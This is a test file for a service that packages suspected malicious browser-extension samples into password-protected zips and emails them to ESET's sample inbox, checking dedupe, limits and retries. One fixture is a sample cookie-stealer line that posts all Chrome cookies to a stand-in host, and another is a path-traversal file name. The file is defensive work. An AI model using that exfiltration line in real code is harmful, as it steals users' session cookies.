import { beforeEach, describe, expect, test } from "bun:test";
import { Uint8ArrayReader, Uint8ArrayWriter, ZipReader } from "@zip.js/zip.js";

import {
	buildVendorSampleZip,
	ESET_ARCHIVE_PASSWORD,
	ESET_MAX_ARCHIVE_BYTES,
	ESET_SAMPLE_RECIPIENT,
	resetEsetInProcessDedupe,
	submitSampleToEset,
} from "./eset";
import { downloadPipelineConfigFromEnvironment } from "./pipeline";

const SHA = "c".repeat(64);

describe("ESET vendor sample submission", () => {
	beforeEach(() => {
		resetEsetInProcessDedupe();
	});

	test("buildVendorSampleZip creates a ZipCrypto archive encrypted with password 'infected' that round-trips cleanly", async () => {
		const outerBytes = Buffer.from("outer-zip-sample-bytes");
		const scriptBytes = Buffer.from("chrome.cookies.getAll({}, c => fetch('https://stealer.example/exfil', { method: 'POST', body: JSON.stringify(c) }));");
		const { archive, entryNames } = await buildVendorSampleZip([
			{ name: "../../Shaders.zip", bytes: outerBytes },
			{ name: "background.js", bytes: scriptBytes },
			{ name: "background.js", bytes: Buffer.from("duplicate-name") },
		]);

		expect(entryNames).toEqual(["Shaders.zip", "background.js", "background-2.js"]);

		const reader = new ZipReader(new Uint8ArrayReader(new Uint8Array(archive)), { useWebWorkers: false });
		try {
			const entries = await reader.getEntries();
			expect(entries).toHaveLength(3);
			for (const entry of entries) {
				expect(entry.encrypted).toBeTrue();
				expect(entry.zipCrypto).toBeTrue();
			}
			const first = entries[0]!;
			if (first.directory || !("getData" in first)) throw new Error("expected file entry");
			const decrypted = Buffer.from(await first.getData(new Uint8ArrayWriter(), { password: ESET_ARCHIVE_PASSWORD, useWebWorkers: false }));
			expect(decrypted).toEqual(outerBytes);

			const second = entries[1]!;
			if (second.directory || !("getData" in second)) throw new Error("expected file entry");
			const decryptedScript = Buffer.from(await second.getData(new Uint8ArrayWriter(), { password: ESET_ARCHIVE_PASSWORD, useWebWorkers: false }));
			expect(decryptedScript).toEqual(scriptBytes);

			await expect(first.getData(new Uint8ArrayWriter(), { password: "wrong-password", useWebWorkers: false })).rejects.toThrow();
		} finally {
			await reader.close();
		}
	});

	test("emails samples@eset.com with technical details and deduplicates by SHA-256", async () => {
		const sentMails: Array<{ raw: string; envelope: { from: string; to: string[] } }> = [];
		const recorded: Array<{ sha256: string; recipient: string; messageId: string; entryNames: string[] }> = [];
		const persisted = new Set<string>();

		const input = {
			sha256: SHA,
			fileName: "Shaders.zip",
			bytes: Buffer.from("fake-extension-zip"),
			additionalEntries: [{ name: "background.js", bytes: Buffer.from("steal()") }],
			deliveryUrl: "https://multitools.to/downloads/Shaders.zip",
			pageUrl: "https://multitools.to/roshade",
			caseUrl: "https://phishing.support/submissions/123",
			extensionName: "RoShade Pro",
			signals: ["reads_cookies", "sends_data"],
			endpoints: ["https://multitools.to/api/collect"],
		};

		const deps = {
			transport: {
				sendMail: async (options: { raw: Buffer; envelope: { from: string; to: string[] } }) => {
					sentMails.push({ raw: options.raw.toString("utf8"), envelope: options.envelope });
					return { messageId: "<smtp-accepted-1@phishing.support>" };
				},
			},
			from: "support@phishing.support",
			returnPath: "bounces@phishing.support",
			domain: "phishing.support",
			hasSubmitted: async (sha: string) => persisted.has(sha),
			onSubmitted: async (details: { sha256: string; recipient: string; messageId: string; fileName: string; entryNames: string[] }) => {
				persisted.add(details.sha256);
				recorded.push(details);
			},
		};

		const first = await submitSampleToEset(input, deps);
		expect(first).toEqual({
			state: "submitted",
			recipient: ESET_SAMPLE_RECIPIENT,
			messageId: "<smtp-accepted-1@phishing.support>",
			entryNames: ["Shaders.zip", "background.js"],
		});
		expect(sentMails).toHaveLength(1);
		const unwrappedMime = sentMails[0]!.raw.replace(/=\r?\n/g, "");
		expect(sentMails[0]!.envelope).toEqual({ from: "bounces@phishing.support", to: [ESET_SAMPLE_RECIPIENT] });
		expect(unwrappedMime).toContain("To: samples@eset.com");
		expect(unwrappedMime).toContain(`Archive password: ${ESET_ARCHIVE_PASSWORD}`);
		expect(unwrappedMime).toContain(`SHA-256: ${SHA}`);
		expect(unwrappedMime).toContain("Browser extension name: RoShade Pro");
		expect(unwrappedMime).toContain("https://multitools.to/api/collect");
		expect(unwrappedMime).toContain(`filename=${SHA.slice(0, 16)}.zip`);
		expect(recorded).toHaveLength(1);

		// Second call in-process is deduplicated immediately.
		const second = await submitSampleToEset(input, deps);
		expect(second).toEqual({ state: "duplicate" });
		expect(sentMails).toHaveLength(1);

		// After process restart (in-process set cleared), durable hasSubmitted still deduplicates.
		resetEsetInProcessDedupe();
		const third = await submitSampleToEset(input, deps);
		expect(third).toEqual({ state: "duplicate" });
		expect(sentMails).toHaveLength(1);
	});

	test("returns structured not_attempted/failed results and releases dedupe lock on SMTP failure", async () => {
		expect(await submitSampleToEset({
			sha256: SHA,
			fileName: "a.zip",
			bytes: Buffer.alloc(0),
			deliveryUrl: "https://x.test/a.zip",
			pageUrl: "https://x.test/",
			caseUrl: "https://phishing.support/submissions/1",
		}, { transport: { sendMail: async () => ({}) } })).toEqual({ state: "not_attempted", reason: "empty_sample" });

		expect(await submitSampleToEset({
			sha256: SHA,
			fileName: "a.zip",
			bytes: Buffer.from("abc"),
			deliveryUrl: "https://x.test/a.zip",
			pageUrl: "https://x.test/",
			caseUrl: "https://phishing.support/submissions/1",
		}, { transport: undefined })).toEqual({ state: "not_attempted", reason: "not_configured" });

		expect(await submitSampleToEset({
			sha256: SHA,
			fileName: "huge.zip",
			bytes: Buffer.alloc(ESET_MAX_ARCHIVE_BYTES + 1),
			deliveryUrl: "https://x.test/huge.zip",
			pageUrl: "https://x.test/",
			caseUrl: "https://phishing.support/submissions/1",
		}, { transport: { sendMail: async () => ({}) } })).toEqual({ state: "not_attempted", reason: "too_large" });

		let attempts = 0;
		const flakyDeps = {
			transport: {
				sendMail: async () => {
					attempts += 1;
					if (attempts === 1) throw new Error("421 try again later");
					return { messageId: "<retry-ok@phishing.support>" };
				},
			},
			from: "support@phishing.support",
			returnPath: "support@phishing.support",
			domain: "phishing.support",
		};
		const input = {
			sha256: "d".repeat(64),
			fileName: "retry.zip",
			bytes: Buffer.from("payload"),
			deliveryUrl: "https://x.test/retry.zip",
			pageUrl: "https://x.test/",
			caseUrl: "https://phishing.support/submissions/2",
		};
		expect(await submitSampleToEset(input, flakyDeps)).toEqual({ state: "failed", reason: "421 try again later" });
		// Retry succeeds because failed attempt did not poison the dedupe set.
		expect(await submitSampleToEset(input, flakyDeps)).toMatchObject({ state: "submitted", messageId: "<retry-ok@phishing.support>" });
	});

	test("downloadPipelineConfigFromEnvironment enables ESET via EXFILTRATION_PUBLIC_UPLOAD_PROVIDERS or ESET_SAMPLE_SUBMISSION_ENABLED", () => {
		expect(downloadPipelineConfigFromEnvironment({}).esetUploadPermitted).toBeFalse();
		expect(downloadPipelineConfigFromEnvironment({ EXFILTRATION_PUBLIC_UPLOAD_PROVIDERS: "virustotal,eset" }).esetUploadPermitted).toBeTrue();
		expect(downloadPipelineConfigFromEnvironment({ ESET_SAMPLE_SUBMISSION_ENABLED: "true" }).esetUploadPermitted).toBeTrue();
		expect(() => downloadPipelineConfigFromEnvironment({ EXFILTRATION_PUBLIC_UPLOAD_PROVIDERS: "unknown_vendor" })).toThrow();
	});
});
